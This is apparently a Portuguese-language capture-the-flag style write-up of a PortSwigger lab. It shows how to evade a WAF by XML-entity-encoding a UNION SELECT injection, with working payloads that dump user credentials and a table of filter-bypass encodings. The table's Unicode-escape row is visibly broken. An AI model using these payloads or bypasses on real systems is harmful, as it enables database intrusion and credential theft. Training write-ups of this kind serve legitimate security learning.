# Lab 03 — SQL Injection with Filter Bypass via XML Encoding

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding  
**Categoria:** Essential Skills

## Objetivo

Burlar um WAF que bloqueia payloads SQL óbvios usando XML entity encoding para ofuscar o payload `UNION SELECT`, extrair credenciais do banco de dados e fazer login como administrador.

## Vulnerabilidade

A verificação de estoque aceita XML e o campo `productId` é injetável em SQL. Um WAF inspeciona a requisição como texto e bloqueia strings como `UNION SELECT`. Ao codificar os caracteres do payload como entidades XML decimais ou hexadecimais, o WAF não reconhece o padrão, mas o parser XML do servidor decodifica as entidades antes de executar a query — o payload chega ao banco intacto.

## Passos para resolver

1. Teste a funcionalidade de verificação de estoque
2. Intercepte no Burp e observe o corpo XML:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <stockCheck>
       <productId>1</productId>
       <storeId>1</storeId>
   </stockCheck>
   ```
3. Tente injetar `1 UNION SELECT NULL--` no `productId` → WAF bloqueia (403)
4. Use a extensão **Hackvertor** no Burp Suite para codificar o payload:
   - Selecione o payload
   - Hackvertor → Encode → XML entities (decimal ou hex)
5. Envie o payload ofuscado — o WAF não bloqueia
6. Continue a exploração com UNION SELECT para extrair credenciais:
   - Primeiro encontre o número de colunas
   - Depois extraia `username` e `password` da tabela `users`
7. Faça login com as credenciais do administrador

## Payload / Arquivo malicioso

Payload inicial com NULL para identificar colunas (versão ofuscada com XML entity encoding decimal):

```xml
<productId>1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; NULL--</productId>
```

Payload para extrair credenciais:

```xml
<productId>1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; username||':'||password FROM users--</productId>
```

Tabela de encoding XML para bypass de WAF:

```
1. XML Entity Encoding (decimal):  UNION → &#85;&#78;&#73;&#79;&#78;
2. XML Entity Encoding (hex):       UNION → &#x55;&#x4e;&#x49;&#x4f;&#x4e;
3. HTML Entity Encoding:            < → &lt;  " → &quot;
4. URL Encoding:                    ' → %27   SPACE → %20
5. Double URL Encoding:             ' → %2527  / → %252f
6. Unicode Escapes:                 ' → '
7. Case variation:                  UNION → uNiOn, UnIoN
8. Comentários SQL:                 UNION → UN/**/ION
9. Whitespace alternativo:          UNION SELECT → UNION%09SELECT (tab)
```

## Por que funciona

O WAF opera na camada HTTP, inspecionando o corpo da requisição como texto bruto. Ao ver `&#85;&#78;&#73;&#79;&#78;` não reconhece o padrão `UNION` e deixa a requisição passar. O servidor de aplicação, ao processar o XML, invoca o parser XML que decodifica todas as entidades antes de usar os valores — `&#85;` → `U`, `&#78;` → `N`, e assim por diante. O banco de dados recebe `UNION SELECT` completo e executa normalmente. O encoding é transparente para o backend mas opaco para o WAF.
